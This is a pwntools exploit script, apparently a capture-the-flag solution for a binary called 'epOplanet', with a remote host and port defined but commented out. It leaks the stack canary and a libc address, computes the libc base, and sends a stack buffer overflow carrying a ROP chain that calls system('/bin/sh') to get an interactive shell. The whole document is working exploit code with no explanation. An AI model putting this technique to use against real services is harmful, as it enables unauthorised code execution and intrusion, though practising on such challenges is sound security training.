from pwn import *

context.update(arch='amd64')

HOST = '185.205.203.123'
PORT = 2003

#io = connect(HOST, PORT)
io = process('./epOplanet');

def choose(opt):
    io.recvuntil(b': ')
    io.sendline(str(opt).encode())

def leak_value(idx):
    choose(0)
    io.recvuntil(b': ')
    io.sendline(str(idx).encode())
    return u64(io.recvn(8))

# leaks
canary = leak_value(11)
leaked_addr  = leak_value(15)

# libc calculations
libc_obj  = ELF('./libc.so.6')
base_addr = leaked_addr - 172490

sys_addr  = base_addr + libc_obj.sym['system']
sh_addr   = base_addr + next(libc_obj.search(b'/bin/sh'))

gadgets = ROP(libc_obj)

rdi_ret = base_addr + gadgets.find_gadget(['pop rdi', 'ret'])[0]
align   = base_addr + gadgets.find_gadget(['ret'])[0]

# final rop
chain = flat(
    align,
    rdi_ret,
    sh_addr,
    sys_addr
)

buf  = b'x' * 88
buf += p64(canary)
buf += cyclic(8)
buf += chain

# overflow
choose(1)
io.recvuntil(b': ')
io.sendline(f"{len(buf)}".encode())

io.recvuntil(b': ')
io.send(buf)

# trigger weird integer path
#choose(2)
#io.sendline(str(0xfffff5be).encode())

# execute rop
#io.recvuntil(b': ', 2)
io.sendline(b'4')

io.interactive()